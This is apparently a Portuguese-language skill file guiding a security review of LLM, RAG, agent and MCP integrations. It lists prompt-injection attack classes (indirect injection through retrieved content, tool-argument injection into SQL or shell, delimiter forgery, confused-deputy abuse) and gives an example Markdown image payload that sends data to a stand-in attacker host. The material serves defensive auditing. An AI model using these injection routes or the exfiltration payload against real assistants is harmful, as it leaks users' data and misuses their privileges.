# SKILL: Segurança de IA, LLM e Agentes

Use esta skill quando o alvo (ou o próprio código analisado) integrar modelos de linguagem em fluxos sensíveis: chatbots, RAG, *tool calling*, agentes, clientes/servidores MCP ou montagem de prompts com entrada não confiável.

## Disciplina central

- **"O modelo pode sofrer prompt injection" NÃO é um achado isolado.** Um achado exige cruzar uma fronteira real: atingir o contexto de outro utilizador, invocar capacidade que o requerente não tem, exfiltrar dados fora da sua autorização ou atingir um *sink* no servidor (SQL, shell, filesystem, SSRF).
- **O bug está no CÓDIGO, não no modelo.** Aponta sempre a linha que monta o prompt, concede a capacidade, executa o argumento sem validar ou confia na saída do modelo.
- **Saída do modelo é entrada não confiável.** Rastreia até ao *sink* final com o mesmo rigor de qualquer input HTTP.
- **Guardrail em prompt não é controlo de segurança.** Instruções do tipo "não reveles o system prompt" não substituem validação em código.

## Classes de ataque

1. **Injeção indireta via conteúdo recuperado/ingerido:** instruções plantadas em documentos RAG, páginas web, uploads, e-mails, issues/PRs, nomes de ficheiro ou respostas de ferramentas que entram no contexto sem delimitação e com capacidades sensíveis ativas.
2. **Injeção de argumentos de ferramenta (saída do modelo → sink):** parâmetros gerados pelo modelo que chegam sem validação a SQL, shell, leitura de ficheiro ou `fetch` (SSRF).
3. **Injeção direta em capacidade privilegiada:** só é achado se o agente tiver privilégios/segredos/endpoints que o próprio utilizador não pode aceder diretamente.
4. **Injeção em template/delimitadores:** concatenação de texto não confiável no prompt que permite forjar turnos de sistema, histórico ou resultados de ferramenta.
5. **Agência excessiva / *confused deputy*:** ferramenta executada com credencial de serviço ou privilégio global sem revalidar a permissão do utilizador no recurso específico (IDOR via tool). *(Credencial de serviço com query sempre filtrada pelo ID autenticado é segura e não é bug.)*
6. **Loops sem limite / abuso de custo e efeitos colaterais:** iterações controladas pelo modelo que disparam chamadas pagas, externas ou destrutivas sem teto ou autorização por ação.
7. **Herança de confiança em sub-agentes / MCP:** sub-agentes ou servidores MCP a receberem sessão completa ou capacidades acima do necessário; respostas de MCP comprometido funcionam como injeção indireta.
8. **Saída insegura e fuga de contexto:** HTML/Markdown renderizado sem sanitização (XSS ou exfiltração via imagem `![x](https://atacante/?d=...)` quando a UI carrega imagens externas sem CSP), segredos reais no system prompt e mistura de histórico/cache/RAG entre utilizadores ou tenants.

## Regra de validação

Antes de reportar, confirma: (1) qual fronteira foi cruzada e quem é o atacante/vítima, (2) a linha de código que confia na entrada/saída, e (3) para *confused deputy*, que falta checagem por recurso **e** o utilizador não faria a ação diretamente.
